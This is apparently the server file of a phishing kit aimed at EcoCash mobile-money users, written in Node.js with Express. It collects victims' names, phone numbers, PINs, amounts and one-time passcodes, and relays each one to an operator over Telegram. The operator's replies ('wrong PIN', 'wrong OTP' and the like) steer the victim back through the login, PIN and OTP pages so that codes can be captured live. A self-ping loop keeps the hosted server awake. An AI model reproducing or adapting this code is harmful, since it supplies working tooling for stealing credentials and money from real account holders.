require('dotenv').config();
const express = require('express');
const path = require('path');
const db = require('../../db');
const tg = require('../../telegram');

const app = express();
// Render provides a PORT env var. Fall back to 3001 for local testing.
const PORT = process.env.PORT || 3001;

app.use(express.json());
app.use(express.urlencoded({ extended: true }));
app.use(express.static(path.join(__dirname, '..', '..', 'public')));

app.post('/api/submit', async (req, res) => {
    const { name, phone, pin, amount } = req.body;
    const requestId = db.createSession(name, phone, pin, amount);
    console.log(`📝 New Application: ${requestId}`);
    await tg.sendApplication(name, phone, pin, amount, requestId);
    res.json({ success: true, requestId });
});

app.post('/api/submit-otp', async (req, res) => {
    const { requestId, otp } = req.body;
    const session = db.getSession(requestId);
    if (!session) return res.status(404).json({ error: "Session not found" });

    db.updateSession(requestId, { otp: otp });
    console.log(`🔐 OTP Received for ${requestId}: ${otp}`);
    await tg.sendOTPVerification(session, otp);
    res.json({ success: true });
});

app.get('/api/status/:id', (req, res) => {
    const session = db.getSession(req.params.id);
    if (!session) return res.status(404).json({ error: "Not found" });
    res.json(session);
});

tg.startPolling(async (action, requestId, messageId, originalText) => {
    const session = db.getSession(requestId);
    if (!session) return;

    if (action === 'approve') {
        db.updateSession(requestId, { status: 'pending_otp' });
        console.log(`✅ ${requestId} APPROVED. Moving to OTP.`);
        await tg.editMessage(messageId, originalText + "\n\n✅ *APPROVED*");
    }
    else if (action === 'reject') {
        db.updateSession(requestId, { status: 'kick_to_form' });
        console.log(`❌ ${requestId} REJECTED. Moving to Form.`);
        await tg.editMessage(messageId, originalText + "\n\n❌ *REJECTED*");
    }
    else if (action === 'correct') {
        db.updateSession(requestId, { status: 'success_page' });
        console.log(`🎉 ${requestId} SUCCESS.`);
        await tg.editMessage(messageId, originalText + "\n\n🎉 *SUCCESSFUL*");
    }
    else if (action === 'wrongpin') {
        db.updateSession(requestId, { status: 'kick_to_login' });
        console.log(`⚠️ ${requestId} WRONG PIN. Moving to Login.`);
        await tg.editMessage(messageId, originalText + "\n\n❌ *WRONG PIN*");
    }
    else if (action === 'wrongotp') {
        db.updateSession(requestId, { status: 'kick_to_otp' });
        console.log(`⚠️ ${requestId} WRONG OTP. Moving to OTP.`);
        await tg.editMessage(messageId, originalText + "\n\n⚠️ *WRONG OTP*");
    }
});

// 🚀 SELF-PINGING LOGIC TO PREVENT RENDER SLEEP
// Only run this if a public URL is provided in the .env file
const SELF_URL = process.env.RENDER_EXTERNAL_URL || process.env.SELF_PING_URL;

if (SELF_URL) {
    // Ping every 4 minutes (240,000 ms) - safely under Netlify Server's 5-minute idle limit
    setInterval(async () => {
        try {
            const res = await fetch(SELF_URL);
            console.log(`⏰ Self-ping to ${SELF_URL} → Status: ${res.status}`);
        } catch (e) {
            console.error(`⚠️ Self-ping failed: ${e.message}`);
        }
    }, 240000); // 4 minutes
    console.log(`🔄 Self-pinger activated for: ${SELF_URL}`);
} else {
    console.log(`ℹ️ SELF_URL not set. Self-pinger disabled (local mode).`);
}

app.listen(PORT, () => {
    console.log(`\n✅ EcoCash Server running at http://localhost:${PORT}`);
});

module.exports = app;